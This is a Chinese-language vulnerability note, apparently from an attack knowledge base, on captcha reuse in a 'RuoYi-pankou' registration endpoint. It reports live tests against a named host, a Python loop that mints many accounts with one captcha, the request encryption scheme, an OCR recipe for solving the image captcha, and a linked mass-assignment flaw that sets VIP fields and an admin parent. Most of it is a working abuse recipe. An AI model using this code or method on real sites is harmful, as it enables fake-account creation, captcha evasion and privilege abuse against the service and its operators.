# RuoYi-pankou 注册验证码复用（无 onetime、无频控）→ 无限铸号

## 实测结论（b.cc，2026-11-12）
| 动作 | 结果 |
|---|---|
| 同 session 一次取码 '4tuv' → 注册 JA77139 | 200 处理成功 |
| 同 session 同码 '4tuv' → 注册 QW25211 | 200 处理成功 |
| 同 session 同码 '4tuv' → 注册 TD47745 | 200 处理成功 |
| 一码 '3uvw' 连续注册 9 个号 | 9/9 全 200 处理成功 |
| 新 session 新码注册已存在 CB07100 | 400 用户已经存在！（证明写库） |
| 60× getRegisterCode | 60/60 返回图码，35.7s，无 429 |
| 同 session 重新取码后旧码 | 400 注册失败，验证码错误！ |
| 新 session 用旧码 | 400 注册失败，验证码失效！ |
| 先交 0000 再交正确码 | 400 注册失败，验证码失效！（失败即销毁） |

## 信封
GET /ruoyi-pankou/login/public-key → {"publicKey":"-----BEGIN PUBLIC KEY-----..."}（直接可用）。
fp/dp = base64(rand16)；encryptedKey=b64(RSA_PKCS1v15(fp))；AES-128-CBC(key=b64decode(fp), iv=b64decode(dp))；encryptedData=b64(cipher)。

## 关键代码片段
```python
def reg(s, uid, pwd, yzm):
    return post(s, "/login/register",
        {"userid": uid, "pwd": pwd, "botuserid": "@tgreplay",
         "yzm": yzm, "puserid": "onepiece"})   # 同一 s、同一 yzm 反复调用

s = new_session()                      # requests.Session(); s.trust_env=False
code = getnewcode(s)                   # getRegisterCode -> ddddocr -> 4 chars
assert reg(s, rand_uid(), rand_pwd(), code)["success"]
for _ in range(8):                     # ← 不重新取码
    d = reg(s, rand_uid(), rand_pwd(), code)
    print(d)                           # 全部 {"code":"200","msg":"处理成功","success":true}
```

## OCR 提点
ddddocr 对 150/160/170/180/190 五档阈值（THRESH_BINARY_INV + 2x2 MORPH_OPEN + 反色）加原图做多数投票，一次成功率≈80-100%；服务端比对大小写不敏感（OCR 'ab9d'、'Ab9d' 均可过）。

## 同族/相关
- 注册接口无字段白名单（mass assignment：vipdj/txsd/sfsddz/username 可自设，puserid 可挂 admin）见 kb code=ruoyi-pankou-register-mass-assignment-vip-field-override。
- 铸出的会员可直接拿 JWT 打认证后接口；/pkuser/getInfo 回显本人 bcrypt xpwd。